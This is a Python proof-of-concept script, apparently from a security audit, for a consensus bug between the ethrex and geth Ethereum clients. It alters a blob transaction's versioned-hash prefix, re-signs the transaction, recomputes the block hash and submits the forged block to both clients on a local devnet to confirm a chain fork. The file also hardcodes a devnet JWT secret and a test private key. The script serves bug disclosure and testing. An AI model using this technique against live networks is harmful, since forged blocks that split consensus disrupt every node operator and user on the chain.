#!/usr/bin/env python3
"""
prove_fork.py — demonstrate item #127 fork:
  Take a block with a valid blob tx (0x01 prefix), flip the prefix to 0x02,
  recompute the transactions root and block hash, then submit to both
  ethrex and geth via engine_newPayloadV4.

  ethrex: VALID   (VALID_BLOB_PREFIXES = [0x01, 0x02])
  geth:   INVALID (only 0x01 allowed)

  Both agree on the block hash → fork is confirmed.
"""

import sys, os, json, time, hashlib, hmac, base64
import rlp
import requests
from eth_account import Account
from eth_keys import keys as eth_keys
from trie import HexaryTrie
from Crypto.Hash import keccak as crypto_keccak

# Kurtosis devnet endpoints (item127-fork enclave)
# Ports update on each enclave restart — check with: kurtosis enclave inspect item127-fork
ETHREX_RPC   = 'http://127.0.0.1:32798'
GETH_RPC     = 'http://127.0.0.1:32803'
ETHREX_AUTH  = 'http://127.0.0.1:32797'
GETH_AUTH    = 'http://127.0.0.1:32801'
JWT_SECRET   = 'dc49981516e8e72b401a63e6405495a32dafc3939b5d6d83cc319ac0388bca1b'

SENDER_KEY  = '0x45a915e4d060149eb4365960e6a7a45f334393093061116b197e3240065ff2d8'
SENDER_ADDR = '0xa94f5374Fce5edBC8E2a8697C15331677e6EbF0B'

BLOB_SIZE = 4096 * 32  # 131072 bytes


# ---------------------------------------------------------------------------
# Utilities
# ---------------------------------------------------------------------------

def keccak256(data: bytes) -> bytes:
    k = crypto_keccak.new(digest_bits=256)
    k.update(data)
    return k.digest()


def make_jwt() -> str:
    secret = bytes.fromhex(JWT_SECRET)
    hdr  = base64.urlsafe_b64encode(b'{"alg":"HS256","typ":"JWT"}').rstrip(b'=')
    pay  = base64.urlsafe_b64encode(json.dumps({"iat": int(time.time())}).encode()).rstrip(b'=')
    msg  = hdr + b'.' + pay
    sig  = base64.urlsafe_b64encode(
               hmac.new(secret, msg, hashlib.sha256).digest()
           ).rstrip(b'=')
    return (msg + b'.' + sig).decode()


def rpc(url, method, params=None, token=None):
    hdr = {'Content-Type': 'application/json'}
    if token:
        hdr['Authorization'] = f'Bearer {token}'
    r = requests.post(url, json={
        'jsonrpc': '2.0', 'id': 1, 'method': method, 'params': params or []
    }, headers=hdr, timeout=20)
    r.raise_for_status()
    data = r.json()
    if 'error' in data:
        raise RuntimeError(f"{method}: {data['error']}")
    return data['result']


def from_hex(s: str) -> bytes:
    return bytes.fromhex(s.removeprefix('0x'))


def to_hex(b: bytes) -> str:
    return '0x' + b.hex()


def int_to_rlp_bytes(n: int) -> bytes:
    """Minimal big-endian bytes for an integer (b'' for 0)."""
    if n == 0:
        return b''
    return n.to_bytes((n.bit_length() + 7) // 8, 'big')


# ---------------------------------------------------------------------------
# Transaction encoding
# ---------------------------------------------------------------------------

def encode_access_list(al_json: list) -> list:
    result = []
    for entry in al_json:
        addr = from_hex(entry['address'])
        keys = [from_hex(k) for k in entry.get('storageKeys', [])]
        result.append([addr, keys])
    return result


def encode_type3_tx_body(tx: dict, override_vhs: list = None) -> bytes:
    """
    Re-encode a type-3 tx body (no blob sidecar) from its JSON fields.
    override_vhs: if provided, a list of bytes to use as blobVersionedHashes.
    Uses the ORIGINAL signature fields (r, s, yParity).
    """
    vhs = override_vhs if override_vhs is not None else [
        from_hex(vh) for vh in tx['blobVersionedHashes']
    ]
    fields = [
        int_to_rlp_bytes(int(tx['chainId'], 16)),
        int_to_rlp_bytes(int(tx['nonce'], 16)),
        int_to_rlp_bytes(int(tx['maxPriorityFeePerGas'], 16)),
        int_to_rlp_bytes(int(tx['maxFeePerGas'], 16)),
        int_to_rlp_bytes(int(tx['gas'], 16)),
        from_hex(tx['to']),
        int_to_rlp_bytes(int(tx['value'], 16)),
        from_hex(tx['input']),
        encode_access_list(tx.get('accessList', [])),
        int_to_rlp_bytes(int(tx['maxFeePerBlobGas'], 16)),
        vhs,
        int_to_rlp_bytes(int(tx['yParity'], 16)),
        int_to_rlp_bytes(int(tx['r'], 16)),
        int_to_rlp_bytes(int(tx['s'], 16)),
    ]
    return b'\x03' + rlp.encode(fields)


def sign_type3_tx_with_new_vhs(tx: dict, new_vhs_bytes: list, private_key_hex: str) -> bytes:
    """
    Build a type-3 tx with modified blobVersionedHashes and RE-SIGN it.

    Signing a modified tx is necessary because the original signature covers the
    original versioned hash bytes; reusing the original (r,s,yParity) with different
    tx content would recover a wrong sender address in ecrecover.
    """
    # 1. Build unsigned tx body (fields 0-10, no signature)
    unsigned_fields = [
        int_to_rlp_bytes(int(tx['chainId'], 16)),
        int_to_rlp_bytes(int(tx['nonce'], 16)),
        int_to_rlp_bytes(int(tx['maxPriorityFeePerGas'], 16)),
        int_to_rlp_bytes(int(tx['maxFeePerGas'], 16)),
        int_to_rlp_bytes(int(tx['gas'], 16)),
        from_hex(tx['to']),
        int_to_rlp_bytes(int(tx['value'], 16)),
        from_hex(tx['input']),
        encode_access_list(tx.get('accessList', [])),
        int_to_rlp_bytes(int(tx['maxFeePerBlobGas'], 16)),
        new_vhs_bytes,   # modified: 0x02 prefix
    ]

    # 2. Signing hash: keccak256(0x03 || rlp(unsigned_fields))
    signing_input = b'\x03' + rlp.encode(unsigned_fields)
    signing_hash = keccak256(signing_input)

    # 3. Sign with private key
    privkey = eth_keys.PrivateKey(bytes.fromhex(private_key_hex.removeprefix('0x')))
    sig = privkey.sign_msg_hash(signing_hash)
    v = sig.v          # 0 or 1
    r = sig.r          # int
    s = sig.s          # int

    # 4. Build signed fields
    signed_fields = unsigned_fields + [
        int_to_rlp_bytes(v),
        int_to_rlp_bytes(r),
        int_to_rlp_bytes(s),
    ]

    # 5. Encode: 0x03 || rlp(signed_fields)
    return b'\x03' + rlp.encode(signed_fields)


def encode_tx_body(tx: dict) -> bytes:
    """Encode any tx body for the transactions trie."""
    tx_type = int(tx['type'], 16)
    if tx_type == 3:
        return encode_type3_tx_body(tx)
    elif tx_type == 2:
        fields = [
            int_to_rlp_bytes(int(tx['chainId'], 16)),
            int_to_rlp_bytes(int(tx['nonce'], 16)),
            int_to_rlp_bytes(int(tx['maxPriorityFeePerGas'], 16)),
            int_to_rlp_bytes(int(tx['maxFeePerGas'], 16)),
            int_to_rlp_bytes(int(tx['gas'], 16)),
            from_hex(tx.get('to', '') or ''),
            int_to_rlp_bytes(int(tx['value'], 16)),
            from_hex(tx['input']),
            encode_access_list(tx.get('accessList', [])),
            int_to_rlp_bytes(int(tx['v'], 16)),
            int_to_rlp_bytes(int(tx['r'], 16)),
            int_to_rlp_bytes(int(tx['s'], 16)),
        ]
        return b'\x02' + rlp.encode(fields)
    elif tx_type == 1:
        fields = [
            int_to_rlp_bytes(int(tx['chainId'], 16)),
            int_to_rlp_bytes(int(tx['nonce'], 16)),
            int_to_rlp_bytes(int(tx['gasPrice'], 16)),
            int_to_rlp_bytes(int(tx['gas'], 16)),
            from_hex(tx.get('to', '') or ''),
            int_to_rlp_bytes(int(tx['value'], 16)),
            from_hex(tx['input']),
            encode_access_list(tx.get('accessList', [])),
            int_to_rlp_bytes(int(tx['v'], 16)),
            int_to_rlp_bytes(int(tx['r'], 16)),
            int_to_rlp_bytes(int(tx['s'], 16)),
        ]
        return b'\x01' + rlp.encode(fields)
    else:
        # Legacy tx (type 0)
        fields = [
            int_to_rlp_bytes(int(tx['nonce'], 16)),
            int_to_rlp_bytes(int(tx['gasPrice'], 16)),
            int_to_rlp_bytes(int(tx['gas'], 16)),
            from_hex(tx.get('to', '') or ''),
            int_to_rlp_bytes(int(tx['value'], 16)),
            from_hex(tx['input']),
            int_to_rlp_bytes(int(tx['v'], 16)),
            int_to_rlp_bytes(int(tx['r'], 16)),
            int_to_rlp_bytes(int(tx['s'], 16)),
        ]
        return rlp.encode(fields)


# ---------------------------------------------------------------------------
# Transactions trie root
# ---------------------------------------------------------------------------

def compute_tx_root(tx_bodies: list) -> bytes:
    """Compute the Ethereum transactions trie root (HexaryTrie of RLP(index) → tx_body)."""
    t = HexaryTrie({})
    for i, body in enumerate(tx_bodies):
        key = rlp.encode(i)   # RLP(uint) → e.g., 0x80 for 0, 0x01 for 1 ...
        t.set(key, body)
    return t.root_hash


# ---------------------------------------------------------------------------
# Prague block hash
# ---------------------------------------------------------------------------

def compute_block_hash_prague(blk: dict, new_tx_root: bytes) -> bytes:
    """
    Compute the keccak256 of the RLP-encoded Prague block header,
    replacing transactionsRoot with new_tx_root.
    Field order: (parentHash, sha3Uncles, miner, stateRoot, txRoot,
    receiptsRoot, logsBloom, difficulty, number, gasLimit, gasUsed,
    timestamp, extraData, mixHash, nonce, baseFeePerGas, withdrawalsRoot,
    blobGasUsed, excessBlobGas, parentBeaconBlockRoot, requestsHash)
    """
    def h(s): return from_hex(s)
    def n(s): return int_to_rlp_bytes(int(s, 16))

    fields = [
        h(blk['parentHash']),
        h(blk['sha3Uncles']),
        h(blk['miner']),
        h(blk['stateRoot']),
        new_tx_root,                              # modified transactionsRoot
        h(blk['receiptsRoot']),
        h(blk['logsBloom']),
        b'',                                      # difficulty = 0 (PoS)
        n(blk['number']),
        n(blk['gasLimit']),
        n(blk['gasUsed']),
        n(blk['timestamp']),
        h(blk['extraData']),
        h(blk['mixHash']),
        b'\x00' * 8,                              # nonce = 0x0000000000000000
        n(blk['baseFeePerGas']),
        h(blk['withdrawalsRoot']),
        n(blk['blobGasUsed']),
        n(blk['excessBlobGas']),
        h(blk['parentBeaconBlockRoot']),
        h(blk['requestsHash']),
    ]
    return keccak256(rlp.encode(fields))


# ---------------------------------------------------------------------------
# Main flow
# ---------------------------------------------------------------------------

def main():
    print("=" * 60)
    print("item #127 fork demonstration")
    print("=" * 60)
    print()

    # ------------------------------------------------------------------
    # Step 1: Submit a valid blob tx (0x01 prefix) to geth's mempool
    # ------------------------------------------------------------------
    print("[1] Submitting valid blob tx (0x01 prefix) to geth...")

    import ckzg
    ts_path = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'trusted_setup.txt')
    ts = ckzg.load_trusted_setup(ts_path, 0)

    blob       = b'\x00' * BLOB_SIZE
    commitment = ckzg.blob_to_kzg_commitment(blob, ts)
    proof      = ckzg.compute_blob_kzg_proof(blob, commitment, ts)
    real_vh    = bytes([0x01]) + hashlib.sha256(commitment).digest()[1:]

    chain_id = int(rpc(GETH_RPC, 'eth_chainId'), 16)
    nonce    = int(rpc(GETH_RPC, 'eth_getTransactionCount', [SENDER_ADDR, 'pending']), 16)
    base_fee = int(rpc(GETH_RPC, 'eth_gasPrice'), 16)
    try:
        blob_fee = int(rpc(GETH_RPC, 'eth_blobBaseFee'), 16)
    except Exception:
        blob_fee = 1

    account = Account.from_key(SENDER_KEY)
    tx_dict = {
        'type': '0x3',
        'chainId': chain_id,
        'nonce': nonce,
        'to': SENDER_ADDR,
        'value': 0,
        'gas': 21000,
        'maxFeePerGas': max(base_fee * 3, 2 * 10**9),
        'maxPriorityFeePerGas': min(10**9, max(base_fee * 3, 2 * 10**9)),
        'maxFeePerBlobGas': max(blob_fee * 3, 10**9),
        'blobVersionedHashes': [to_hex(real_vh)],
        'data': b'',
    }
    signed = account.sign_transaction(tx_dict, blobs=[blob])
    raw_tx = to_hex(signed.raw_transaction)

    tx_hash = rpc(GETH_RPC, 'eth_sendRawTransaction', [raw_tx])
    print(f"  geth accepted tx: {tx_hash}")
    print(f"  versioned hash (0x01): {to_hex(real_vh)}")

    # ------------------------------------------------------------------
    # Step 2: Wait for the tx to be included in a block
    # ------------------------------------------------------------------
    print("\n[2] Waiting for inclusion (up to 120s)...")
    receipt = None
    for _ in range(60):
        receipt = rpc(GETH_RPC, 'eth_getTransactionReceipt', [tx_hash])
        if receipt:
            break
        time.sleep(2)

    if not receipt:
        print("  ERROR: timed out — no receipt")
        sys.exit(1)

    block_num = receipt['blockNumber']
    print(f"  Included in block {int(block_num, 16)} ({block_num})")

    # ------------------------------------------------------------------
    # Step 3: Fetch the block with all transactions
    # ------------------------------------------------------------------
    print(f"\n[3] Fetching block {block_num}...")
    blk = rpc(GETH_RPC, 'eth_getBlockByNumber', [block_num, True])
    txs = blk['transactions']
    print(f"  Block hash: {blk['hash']}")
    print(f"  Transactions: {len(txs)}")

    # ------------------------------------------------------------------
    # Step 4: Re-encode all tx bodies; flip 0x01 → 0x02 in the blob tx
    # ------------------------------------------------------------------
    print("\n[4] Encoding tx bodies; flipping versioned hash in blob tx...")

    original_bodies = []
    modified_bodies = []
    modified_vhs    = []   # for expectedBlobVersionedHashes param

    for i, tx in enumerate(txs):
        orig = encode_tx_body(tx)
        original_bodies.append(orig)

        if int(tx['type'], 16) == 3:
            new_vhs_bytes = [bytes([0x02]) + from_hex(vh)[1:] for vh in tx['blobVersionedHashes']]
            # Re-sign: the signature must cover the NEW versioned hashes,
            # otherwise ecrecover returns the wrong sender address.
            resigned_body = sign_type3_tx_with_new_vhs(tx, new_vhs_bytes, SENDER_KEY)
            modified_bodies.append(resigned_body)
            for vh in new_vhs_bytes:
                modified_vhs.append(to_hex(vh))
            print(f"  tx[{i}] blob: 0x01...{from_hex(tx['blobVersionedHashes'][0]).hex()[2:8]} → 0x02...{new_vhs_bytes[0].hex()[2:8]}")
            print(f"  (re-signed with sender private key)")
        else:
            modified_bodies.append(orig)

    # ------------------------------------------------------------------
    # Step 5: Sanity-check original tx root, then compute new tx root
    # ------------------------------------------------------------------
    print("\n[5] Computing transactions roots...")

    orig_root_computed = compute_tx_root(original_bodies)
    orig_root_header   = from_hex(blk['transactionsRoot'])

    if orig_root_computed != orig_root_header:
        print(f"  ERROR: tx root mismatch on original block!")
        print(f"    header:   {to_hex(orig_root_header)}")
        print(f"    computed: {to_hex(orig_root_computed)}")
        sys.exit(1)
    print(f"  Original txRoot verified: {to_hex(orig_root_header)}")

    new_tx_root = compute_tx_root(modified_bodies)
    print(f"  Modified txRoot:          {to_hex(new_tx_root)}")

    # ------------------------------------------------------------------
    # Step 6: Compute the new block hash
    # ------------------------------------------------------------------
    print("\n[6] Computing new block hash...")
    new_block_hash_bytes = compute_block_hash_prague(blk, new_tx_root)
    new_block_hash = to_hex(new_block_hash_bytes)
    print(f"  Original blockHash: {blk['hash']}")
    print(f"  Modified blockHash: {new_block_hash}")

    # ------------------------------------------------------------------
    # Step 7: Build the ExecutionPayload (engine_newPayloadV4 format)
    # ------------------------------------------------------------------
    print("\n[7] Building ExecutionPayload...")

    withdrawals = blk.get('withdrawals', [])
    parent_beacon_root = blk.get('parentBeaconBlockRoot', '0x' + '00' * 32)
    execution_requests = []  # empty — no validator exits/deposits in devnet

    payload = {
        'parentHash':    blk['parentHash'],
        'feeRecipient':  blk['miner'],
        'stateRoot':     blk['stateRoot'],       # unchanged (tx execution result same for 0x01 vs 0x02)
        'receiptsRoot':  blk['receiptsRoot'],
        'logsBloom':     blk['logsBloom'],
        'prevRandao':    blk['mixHash'],
        'blockNumber':   blk['number'],
        'gasLimit':      blk['gasLimit'],
        'gasUsed':       blk['gasUsed'],
        'timestamp':     blk['timestamp'],
        'extraData':     blk['extraData'],
        'baseFeePerGas': blk['baseFeePerGas'],
        'blockHash':     new_block_hash,
        'transactions':  [to_hex(b) for b in modified_bodies],
        'withdrawals':   withdrawals,
        'blobGasUsed':   blk['blobGasUsed'],
        'excessBlobGas': blk['excessBlobGas'],
    }

    print(f"  payload.blockHash:              {new_block_hash}")
    print(f"  expectedBlobVersionedHashes:    {modified_vhs}")

    # ------------------------------------------------------------------
    # Step 8: Submit to both ELs via engine_newPayloadV4
    # ------------------------------------------------------------------
    print("\n[8] Submitting to both ELs via engine_newPayloadV4...")

    params = [payload, modified_vhs, parent_beacon_root, execution_requests]

    print("\n  --- ethrex ---")
    jwt = make_jwt()
    try:
        ethrex_res = rpc(ETHREX_AUTH, 'engine_newPayloadV4', params, token=jwt)
        ethrex_status = ethrex_res.get('status', '?')
        ethrex_err    = ethrex_res.get('validationError', '')
        print(f"  status:          {ethrex_status}")
        if ethrex_err:
            print(f"  validationError: {ethrex_err}")
    except Exception as e:
        ethrex_status = 'RPC_ERROR'
        print(f"  ERROR: {e}")

    print("\n  --- geth ---")
    jwt = make_jwt()
    try:
        geth_res = rpc(GETH_AUTH, 'engine_newPayloadV4', params, token=jwt)
        geth_status = geth_res.get('status', '?')
        geth_err    = geth_res.get('validationError', '')
        print(f"  status:          {geth_status}")
        if geth_err:
            print(f"  validationError: {geth_err}")
    except Exception as e:
        geth_status = 'RPC_ERROR'
        print(f"  ERROR: {e}")

    # ------------------------------------------------------------------
    # Step 9: Verdict
    # ------------------------------------------------------------------
    print()
    print("=" * 60)
    print("VERDICT")
    print(f"  ethrex → {ethrex_status}")
    print(f"  geth   → {geth_status}")

    if ethrex_status == 'VALID' and geth_status not in ('VALID', 'SYNCING'):
        print()
        print("  *** FORK CONFIRMED ***")
        print("  ethrex accepted the 0x02-prefix blob block; geth rejected it.")
        print("  Any node proposing this block would fork the network.")
    elif ethrex_status == geth_status:
        print()
        print("  Both clients agreed — no fork demonstrated.")
        sys.exit(1)
    else:
        print()
        print(f"  Unexpected result — investigate further.")

    print()


if __name__ == '__main__':
    main()
